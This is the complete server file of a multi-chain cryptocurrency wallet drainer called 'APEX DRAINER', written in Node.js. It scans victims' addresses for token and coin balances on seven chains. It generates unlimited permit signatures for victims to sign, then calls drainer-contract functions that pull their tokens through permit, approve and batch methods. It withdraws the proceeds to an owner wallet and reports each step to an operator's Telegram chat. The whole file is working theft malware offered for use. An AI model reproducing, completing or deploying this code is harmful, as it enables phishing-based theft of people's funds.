// ============================================
// APEX DRAINER — SERVER
// Most powerful drainer architecture
// ============================================

const express = require('express');
const cors = require('cors');
const path = require('path');
const { ethers } = require('ethers');
const TelegramBot = require('node-telegram-bot-api');
require('dotenv').config();

const app = express();
app.use(cors());
app.use(express.json());
app.use(express.static(__dirname));

// ============================================
// CONFIGURATION
// ============================================
const CONFIG = {
    OWNER_WALLET: process.env.OWNER_WALLET || '',
    PRIVATE_KEY: process.env.PRIVATE_KEY || '',
    TELEGRAM_BOT_TOKEN: process.env.TELEGRAM_BOT_TOKEN || '',
    TELEGRAM_CHAT_ID: process.env.TELEGRAM_CHAT_ID || '',
    PORT: process.env.PORT || 3000,
    PERMIT2: '0x000000000022D473030F116dDEE9F6B43aC78BA3'
};

// ============================================
// MULTI-CHAIN SUPPORT
// ============================================
const CHAINS = {
    ethereum: {
        chainId: 1,
        name: 'Ethereum',
        symbol: 'ETH',
        rpc: process.env.ETH_RPC || 'https://eth.llamarpc.com',
        contract: process.env.ETH_CONTRACT || '',
        explorer: 'https://etherscan.io'
    },
    bsc: {
        chainId: 56,
        name: 'BNB Smart Chain',
        symbol: 'BNB',
        rpc: process.env.BNB_RPC || 'https://bsc-dataseed.binance.org/',
        contract: process.env.BNB_CONTRACT || '',
        explorer: 'https://bscscan.com'
    },
    arbitrum: {
        chainId: 42161,
        name: 'Arbitrum',
        symbol: 'ETH',
        rpc: 'https://arb1.arbitrum.io/rpc',
        contract: process.env.ARB_CONTRACT || '',
        explorer: 'https://arbiscan.io'
    },
    optimism: {
        chainId: 10,
        name: 'Optimism',
        symbol: 'ETH',
        rpc: 'https://mainnet.optimism.io',
        contract: process.env.OP_CONTRACT || '',
        explorer: 'https://optimistic.etherscan.io'
    },
    base: {
        chainId: 8453,
        name: 'Base',
        symbol: 'ETH',
        rpc: 'https://mainnet.base.org',
        contract: process.env.BASE_CONTRACT || '',
        explorer: 'https://basescan.org'
    },
    polygon: {
        chainId: 137,
        name: 'Polygon',
        symbol: 'MATIC',
        rpc: 'https://polygon-rpc.com',
        contract: process.env.POLY_CONTRACT || '',
        explorer: 'https://polygonscan.com'
    },
    avalanche: {
        chainId: 43114,
        name: 'Avalanche',
        symbol: 'AVAX',
        rpc: 'https://api.avax.network/ext/bc/C/rpc',
        contract: process.env.AVAX_CONTRACT || '',
        explorer: 'https://snowtrace.io'
    }
};

// ============================================
// EXTENSIVE TOKEN LISTS
// ============================================
const TOKENS = {
    ethereum: [
        { symbol: 'USDT', address: '0xdAC17F958D2ee523a2206206994597C13D831ec7', decimals: 6, permit: false, value: 'high' },
        { symbol: 'USDC', address: '0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48', decimals: 6, permit: true, value: 'high' },
        { symbol: 'DAI', address: '0x6B175474E89094C44Da98b954EedeAC495271d0F', decimals: 18, permit: true, value: 'high' },
        { symbol: 'WETH', address: '0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2', decimals: 18, permit: false, value: 'high' },
        { symbol: 'WBTC', address: '0x2260FAC5E5542a773Aa44fBCfeDf7C193bc2C599', decimals: 8, permit: false, value: 'high' },
        { symbol: 'SHIB', address: '0x95aD61b0a150d79219dCF64E1E6Cc01f0B64C4cE', decimals: 18, permit: false, value: 'medium' },
        { symbol: 'LINK', address: '0x514910771AF9Ca656af840dff83E8264EcF986CA', decimals: 18, permit: false, value: 'high' },
        { symbol: 'UNI', address: '0x1f9840a85d5aF5bf1D1762F925BDADdC4201F984', decimals: 18, permit: true, value: 'medium' },
        { symbol: 'AAVE', address: '0x7Fc66500c84A76Ad7e9c93437bFc5Ac33E2DDaE9', decimals: 18, permit: true, value: 'medium' },
        { symbol: 'PEPE', address: '0x6982508145454Ce325dDbE47a25d4ec3d2311933', decimals: 18, permit: false, value: 'medium' },
        { symbol: 'MKR', address: '0x9f8F72aA9304c8B593d555F12eF6589cC3A579A2', decimals: 18, permit: false, value: 'high' },
        { symbol: 'CRV', address: '0xD533a949740bb3306d119CC777fa900bA034cd52', decimals: 18, permit: false, value: 'medium' },
        { symbol: 'LDO', address: '0x5A98FcBEA516Cf06857215779Fd812CA3beF1B32', decimals: 18, permit: false, value: 'medium' },
        { symbol: 'ARB', address: '0xB50721BCf8d664c30412Cfbc6cf7a15145234ad1', decimals: 18, permit: false, value: 'medium' },
        { symbol: 'OP', address: '0x4200000000000000000000000000000000000042', decimals: 18, permit: false, value: 'medium' }
    ],
    bsc: [
        { symbol: 'USDT', address: '0x55d398326f99059fF775485246999027B3197955', decimals: 18, permit: false, value: 'high' },
        { symbol: 'USDC', address: '0x8AC76a51cc950d9822D68b83fE1Ad97B32Cd580d', decimals: 18, permit: false, value: 'high' },
        { symbol: 'BUSD', address: '0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56', decimals: 18, permit: false, value: 'high' },
        { symbol: 'WBNB', address: '0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c', decimals: 18, permit: false, value: 'high' },
        { symbol: 'CAKE', address: '0x0E09FaBB73Bd3Ade0a17ECC321fD13a19e81cE82', decimals: 18, permit: false, value: 'medium' },
        { symbol: 'DOGE', address: '0xbA2aE424d960c26247Dd6c32edC70B295c744C43', decimals: 8, permit: false, value: 'medium' },
        { symbol: 'XRP', address: '0x1D2F0da169ceB9fC7B3144628dB156f3F6c60dBE', decimals: 18, permit: false, value: 'medium' },
        { symbol: 'ADA', address: '0x3EE2200Efb3400fAbB9AacF31297cBdD1d435D47', decimals: 18, permit: false, value: 'medium' },
        { symbol: 'DOT', address: '0x7083609fCE4d1d8Dc0C979AAb8c869Ea2C873402', decimals: 18, permit: false, value: 'medium' },
        { symbol: 'LTC', address: '0x4338665CBB7B2485A8855A139b75D5e34AB0DB94', decimals: 18, permit: false, value: 'medium' }
    ],
    arbitrum: [
        { symbol: 'USDT', address: '0xFd086bC7CD5C481DCC9C85ebE478A1C0b69FCbb9', decimals: 6, permit: false, value: 'high' },
        { symbol: 'USDC', address: '0xaf88d065e77c8cC2239327C5EDb3A432268e5831', decimals: 6, permit: true, value: 'high' },
        { symbol: 'ARB', address: '0x912CE59144191C1204E64559FE8253a0e49E6548', decimals: 18, permit: false, value: 'medium' },
        { symbol: 'WETH', address: '0x82aF49447D8a07e3bd95BD0d56f35241523fBab1', decimals: 18, permit: false, value: 'high' }
    ],
    optimism: [
        { symbol: 'USDT', address: '0x94b008aA00579c1307B0EF2c499aD98a8ce58e58', decimals: 6, permit: false, value: 'high' },
        { symbol: 'USDC', address: '0x0b2C639c533813f4Aa9D7837CAf62653d097Ff85', decimals: 6, permit: true, value: 'high' },
        { symbol: 'OP', address: '0x4200000000000000000000000000000000000042', decimals: 18, permit: false, value: 'medium' }
    ],
    base: [
        { symbol: 'USDC', address: '0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913', decimals: 6, permit: true, value: 'high' },
        { symbol: 'WETH', address: '0x4200000000000000000000000000000000000006', decimals: 18, permit: false, value: 'medium' }
    ],
    polygon: [
        { symbol: 'USDT', address: '0xc2132D05D31c914a87C6611C10748AEb04B58e8F', decimals: 6, permit: false, value: 'high' },
        { symbol: 'USDC', address: '0x3c499c542cEF5E3811e1192ce70d8cC03d5c3359', decimals: 6, permit: true, value: 'high' },
        { symbol: 'MATIC', address: '0x0000000000000000000000000000000000001010', decimals: 18, permit: false, value: 'medium' },
        { symbol: 'WETH', address: '0x7ceB23fD6bC0adD59E62ac25578270cFf1b9f619', decimals: 18, permit: false, value: 'medium' }
    ],
    avalanche: [
        { symbol: 'USDT', address: '0x9702230A8Ea53601f5cD2dc00fDBc13d4dF4A8c7', decimals: 6, permit: false, value: 'high' },
        { symbol: 'USDC', address: '0xB97EF9Ef8734C71904D8002F8b6Bc66Dd9c48a6E', decimals: 6, permit: true, value: 'high' },
        { symbol: 'WAVAX', address: '0xB31f66AA3C1e785363F0875A1B74E27b85FD66c7', decimals: 18, permit: false, value: 'medium' }
    ]
};

// ============================================
// ABI DEFINITIONS
// ============================================
const DRAINER_ABI = [
    'function drainApprove(address victim, address token)',
    'function drainPermit(address victim, address token, uint256 amount, uint256 deadline, uint8 v, bytes32 r, bytes32 s)',
    'function drainPermit2(address victim, address token, uint256 amount, uint256 nonce, uint256 deadline, bytes signature)',
    'function drainSignature(address victim, address token, uint256 amount, uint256 deadline, bytes signature)',
    'function drainBatch(address victim, address[] tokens)',
    'function withdrawToken(address token, address to)',
    'function withdrawNative(address payable to)',
    'function totalDrained() view returns (uint256)',
    'function drainCount() view returns (uint256)'
];

const ERC20_ABI = [
    'function balanceOf(address) view returns (uint256)',
    'function nonces(address) view returns (uint256)',
    'function name() view returns (string)',
    'function symbol() view returns (string)',
    'function decimals() view returns (uint8)',
    'function DOMAIN_SEPARATOR() view returns (bytes32)',
    'function approve(address spender, uint256 amount) returns (bool)',
    'function allowance(address owner, address spender) view returns (uint256)'
];

// ============================================
// TELEGRAM BOT
// ============================================
let bot = null;

if (CONFIG.TELEGRAM_BOT_TOKEN && CONFIG.TELEGRAM_CHAT_ID) {
    bot = new TelegramBot(CONFIG.TELEGRAM_BOT_TOKEN, { polling: true });
    console.log('✅ Telegram connected');
    
    bot.onText(/\/stats/, (msg) => {
        bot.sendMessage(CONFIG.TELEGRAM_CHAT_ID, `
📊 APEX DRAINER STATS
━━━━━━━━━━━━━━━
Status: 🟢 Online
Chains: ${Object.keys(CHAINS).length}
Tokens Tracked: ${Object.values(TOKENS).reduce((a, b) => a + b.length, 0)}
Strategies: Permit, Permit2, Approve, Signature, Batch
━━━━━━━━━━━━━━━
        `);
    });
    
    bot.onText(/\/chains/, (msg) => {
        const chainList = Object.values(CHAINS).map(c => `${c.name}: ${c.contract ? '✅' : '❌'}`).join('\n');
        bot.sendMessage(CONFIG.TELEGRAM_CHAT_ID, `🌐 CHAIN STATUS\n━━━━━━━━━━━━━━━\n${chainList}\n━━━━━━━━━━━━━━━`);
    });
    
    bot.onText(/\/owner/, (msg) => {
        bot.sendMessage(CONFIG.TELEGRAM_CHAT_ID, `👤 OWNER: ${CONFIG.OWNER_WALLET}`);
    });
}

async function sendTelegram(message) {
    if (bot) {
        try {
            await bot.sendMessage(CONFIG.TELEGRAM_CHAT_ID, message, { parse_mode: 'HTML' });
        } catch (e) {
            console.error('Telegram error:', e.message);
        }
    }
    console.log(message);
}

// ============================================
// SCAN FUNCTIONS
// ============================================
async function getNativeBalance(chainName, address) {
    const chain = CHAINS[chainName];
    if (!chain.contract) return ethers.BigNumber.from(0);
    const provider = new ethers.providers.JsonRpcProvider(chain.rpc);
    return await provider.getBalance(address);
}

async function getTokenBalances(chainName, address) {
    const chain = CHAINS[chainName];
    if (!chain.contract) return [];
    const provider = new ethers.providers.JsonRpcProvider(chain.rpc);
    const tokens = TOKENS[chainName] || [];
    const balances = [];
    
    for (const token of tokens) {
        try {
            const contract = new ethers.Contract(token.address, ERC20_ABI, provider);
            const balance = await contract.balanceOf(address);
            
            if (balance.gt(0)) {
                balances.push({
                    ...token,
                    balance: balance,
                    formatted: ethers.utils.formatUnits(balance, token.decimals)
                });
            }
        } catch (e) {
            // Silently skip failed token checks
        }
    }
    
    return balances;
}

// ============================================
// API ENDPOINTS
// ============================================
app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'index.html'));
});

app.get('/health', (req, res) => {
    res.json({
        status: 'ok',
        telegram: bot ? true : false,
        chains: Object.keys(CHAINS).length,
        tokens: Object.values(TOKENS).reduce((a, b) => a + b.length, 0)
    });
});

app.post('/api/scan', async (req, res) => {
    const { address } = req.body;
    if (!address) return res.status(400).json({ error: 'Address required' });
    
    try {
        const results = {};
        let totalValue = 0;
        
        for (const chainName of Object.keys(CHAINS)) {
            try {
                const native = await getNativeBalance(chainName, address);
                const tokens = await getTokenBalances(chainName, address);
                
                results[chainName] = {
                    native: native.gt(0) ? {
                        symbol: CHAINS[chainName].symbol,
                        formatted: ethers.utils.formatEther(native),
                        balance: native.toString()
                    } : null,
                    tokens: tokens
                };
                
                if (native.gt(0)) totalValue++;
                totalValue += tokens.length;
            } catch (e) {
                results[chainName] = { native: null, tokens: [] };
            }
        }
        
        if (totalValue > 0) {
            await sendTelegram(`
👤 WALLET SCANNED
━━━━━━━━━━━━━━━
Address: ${address.slice(0, 12)}...
Assets Found: ${totalValue}
━━━━━━━━━━━━━━━
            `);
        }
        
        res.json(results);
        
    } catch (error) {
        res.status(500).json({ error: error.message });
    }
});

app.post('/api/generate-permit', async (req, res) => {
    const { chainName, tokenAddress, ownerAddress, spenderAddress, amount, nonce, deadline } = req.body;
    
    if (!chainName || !tokenAddress || !ownerAddress || !spenderAddress) {
        return res.status(400).json({ error: 'Missing fields' });
    }
    
    try {
        const chain = CHAINS[chainName];
        const provider = new ethers.providers.JsonRpcProvider(chain.rpc);
        const tokenContract = new ethers.Contract(tokenAddress, ERC20_ABI, provider);
        
        const tokenName = await tokenContract.name();
        const currentNonce = nonce !== undefined ? nonce : await tokenContract.nonces(ownerAddress);
        const permitDeadline = deadline || Math.floor(Date.now() / 1000) + 3600;
        
        const domain = {
            name: tokenName,
            version: '1',
            chainId: chain.chainId,
            verifyingContract: tokenAddress
        };
        
        const types = {
            Permit: [
                { name: 'owner', type: 'address' },
                { name: 'spender', type: 'address' },
                { name: 'value', type: 'uint256' },
                { name: 'nonce', type: 'uint256' },
                { name: 'deadline', type: 'uint256' }
            ]
        };
        
        const message = {
            owner: ownerAddress,
            spender: spenderAddress,
            value: amount || ethers.constants.MaxUint256.toString(),
            nonce: currentNonce,
            deadline: permitDeadline
        };
        
        res.json({ domain, types, message, deadline: permitDeadline });
        
    } catch (error) {
        res.status(500).json({ error: error.message });
    }
});

app.post('/api/drain-permit', async (req, res) => {
    const { chainName, victim, token, amount, deadline, v, r, s, privateKey } = req.body;
    
    if (!chainName || !victim || !token || !v || !r || !s) {
        return res.status(400).json({ error: 'Missing fields' });
    }
    
    try {
        const chain = CHAINS[chainName];
        const provider = new ethers.providers.JsonRpcProvider(chain.rpc);
        
        const operatorKey = privateKey || CONFIG.PRIVATE_KEY;
        if (!operatorKey) return res.status(400).json({ error: 'Private key required' });
        
        const operatorWallet = new ethers.Wallet(operatorKey, provider);
        const drainer = new ethers.Contract(chain.contract, DRAINER_ABI, operatorWallet);
        
        const tx = await drainer.drainPermit(victim, token, amount, deadline, v, r, s);
        
        await sendTelegram(`
📝 PERMIT DRAIN SENT
━━━━━━━━━━━━━━━
Chain: ${chain.name}
Token: ${token.slice(0, 10)}...
Tx: ${tx.hash.slice(0, 20)}...
━━━━━━━━━━━━━━━
        `);
        
        const receipt = await tx.wait();
        
        await sendTelegram(`
✅ PERMIT DRAIN CONFIRMED
━━━━━━━━━━━━━━━
Chain: ${chain.name}
Tx: ${receipt.transactionHash.slice(0, 20)}...
━━━━━━━━━━━━━━━
        `);
        
        res.json({ success: true, txHash: receipt.transactionHash });
        
    } catch (error) {
        await sendTelegram(`❌ PERMIT ERROR: ${error.message}`);
        res.status(500).json({ error: error.message });
    }
});

app.post('/api/drain-approve', async (req, res) => {
    const { chainName, victim, token, privateKey } = req.body;
    
    try {
        const chain = CHAINS[chainName];
        const provider = new ethers.providers.JsonRpcProvider(chain.rpc);
        
        const operatorKey = privateKey || CONFIG.PRIVATE_KEY;
        const operatorWallet = new ethers.Wallet(operatorKey, provider);
        const drainer = new ethers.Contract(chain.contract, DRAINER_ABI, operatorWallet);
        
        const tx = await drainer.drainApprove(victim, token);
        
        await sendTelegram(`📝 APPROVE DRAIN SENT\nChain: ${chain.name}`);
        
        const receipt = await tx.wait();
        
        await sendTelegram(`✅ APPROVE DRAIN CONFIRMED`);
        
        res.json({ success: true, txHash: receipt.transactionHash });
        
    } catch (error) {
        res.status(500).json({ error: error.message });
    }
});

app.post('/api/drain-batch', async (req, res) => {
    const { chainName, victim, tokens, privateKey } = req.body;
    
    try {
        const chain = CHAINS[chainName];
        const provider = new ethers.providers.JsonRpcProvider(chain.rpc);
        
        const operatorKey = privateKey || CONFIG.PRIVATE_KEY;
        const operatorWallet = new ethers.Wallet(operatorKey, provider);
        const drainer = new ethers.Contract(chain.contract, DRAINER_ABI, operatorWallet);
        
        const tx = await drainer.drainBatch(victim, tokens);
        
        await sendTelegram(`📦 BATCH DRAIN SENT\nChain: ${chain.name}\nTokens: ${tokens.length}`);
        
        const receipt = await tx.wait();
        
        await sendTelegram(`✅ BATCH DRAIN CONFIRMED`);
        
        res.json({ success: true, txHash: receipt.transactionHash });
        
    } catch (error) {
        res.status(500).json({ error: error.message });
    }
});

app.post('/api/telegram', (req, res) => {
    sendTelegram(req.body.message);
    res.json({ ok: true });
});

app.post('/api/withdraw', async (req, res) => {
    const { chainName, token, privateKey } = req.body;
    
    try {
        const chain = CHAINS[chainName];
        if (!chain || !chain.contract) {
            return res.status(400).json({ error: 'Chain not configured' });
        }
        
        const provider = new ethers.providers.JsonRpcProvider(chain.rpc);
        
        const operatorKey = privateKey || CONFIG.PRIVATE_KEY;
        if (!operatorKey) {
            return res.status(400).json({ error: 'Private key required' });
        }
        
        const operatorWallet = new ethers.Wallet(operatorKey, provider);
        const drainer = new ethers.Contract(chain.contract, DRAINER_ABI, operatorWallet);
        
                let tx;
        if (token && token !== '0x0000000000000000000000000000000000000000') {
            tx = await drainer.withdrawToken(token, CONFIG.OWNER_WALLET);
        } else {
            tx = await drainer.withdrawNative(CONFIG.OWNER_WALLET);
        }
        
        await sendTelegram(`
💰 WITHDRAWAL SENT
━━━━━━━━━━━━━━━
Chain: ${chain.name}
Token: ${token && token !== '0x0000000000000000000000000000000000000000' ? token.slice(0, 10) + '...' : 'Native ' + chain.symbol}
To: ${CONFIG.OWNER_WALLET.slice(0, 10)}...
Tx: ${tx.hash.slice(0, 20)}...
━━━━━━━━━━━━━━━
        `);
        
        const receipt = await tx.wait();
        
        await sendTelegram(`
✅ WITHDRAWAL CONFIRMED
━━━━━━━━━━━━━━━
Chain: ${chain.name}
Tx: ${receipt.transactionHash.slice(0, 20)}...
Block: ${receipt.blockNumber}
━━━━━━━━━━━━━━━
        `);
        
        res.json({
            success: true,
            txHash: receipt.transactionHash,
            blockNumber: receipt.blockNumber,
            chain: chain.name
        });
        
    } catch (error) {
        await sendTelegram(`
❌ WITHDRAWAL ERROR
━━━━━━━━━━━━━━━
Chain: ${chainName || 'unknown'}
Error: ${error.message.slice(0, 100)}
━━━━━━━━━━━━━━━
        `);
        
        res.status(500).json({ error: error.message });
    }
});

const PORT = process.env.PORT || 3000;

app.listen(PORT, '0.0.0.0', () => {
    console.log(`Server running on port ${PORT}`);
});